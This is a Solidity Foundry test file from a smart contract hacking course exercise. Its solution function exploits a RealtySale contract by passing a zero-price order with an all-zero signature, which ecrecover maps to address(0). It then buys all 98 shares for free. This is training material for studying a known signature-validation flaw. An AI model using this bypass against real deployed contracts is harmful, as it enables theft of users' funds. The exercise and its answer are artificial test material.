// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import "../../src/replay-attack-2/RealtySale.sol";
import "../../src/replay-attack-2/RealtyToken.sol";
import "../../src/replay-attack-2/Structs.sol";

contract TestRA2 is Test {

    address deployer = makeAddr("deployer");
    address user1 = makeAddr("user1");
    address user2 = makeAddr("user2");
    address attacker = makeAddr("attacker");

    RealtySale realtySale;
    RealtyToken realtyToken;

    function setUp() public {
        /** SETUP EXERCISE - DON'T CHANGE ANYTHING HERE */

        vm.deal(attacker, 1 ether);
        vm.startPrank(deployer);
        realtySale = new RealtySale();
        realtyToken = RealtyToken(realtySale.getTokenContract());
        
        // User tries to buy without sending ETH - should revert
        vm.stopPrank();
        vm.startPrank(user1);
        vm.expectRevert("not enough ETH");
        realtySale.buy();
        vm.stopPrank();

        // Give users ether
        vm.deal(user1, 10 ether);
        vm.deal(user2, 10 ether);

        // Some users buy tokens (1 ETH each share)
        vm.prank(user1);
        realtySale.buy{value: 1 ether}();
        vm.stopPrank();
        vm.startPrank(user2);
        realtySale.buy{value: 1 ether}();
        vm.stopPrank();

        // 2 ETH in contract
        assertEq(address(realtySale).balance, 2 ether);

        // Buyer got their share token
        assertEq(realtyToken.balanceOf(user1), 1);
        assertEq(realtyToken.balanceOf(user2), 1);
    }

    function testRealtySaleAttack() public {
        /** CODE YOUR SOLUTION HERE */
        bytes32 SHARE_PRICE_TYPEHASH = keccak256("SharePrice(uint256 expires,uint256 price)");
        vm.startPrank(attacker);
                SharePrice memory sp = SharePrice({
                expires: block.timestamp + 1 days,
                price: 0
            });

    // empty signature - ecrecover(digest, 0, 0, 0) == address(0)
            Signature memory emptySig = Signature({
                v: uint8(0),
                r: bytes32(0),
                s: bytes32(0)
            });
        for (int i = 0; i < 98; i++)
        {
        realtySale.buyWithOracle(sp, emptySig);
        }

        /** SUCCESS CONDITIONS */

		// Attacker bought all 98 shares
        assertEq(realtyToken.balanceOf(attacker), 98);

		// No more shares left :(
        assertEq(realtyToken.maxSupply(), realtyToken.lastTokenID());
    }
}
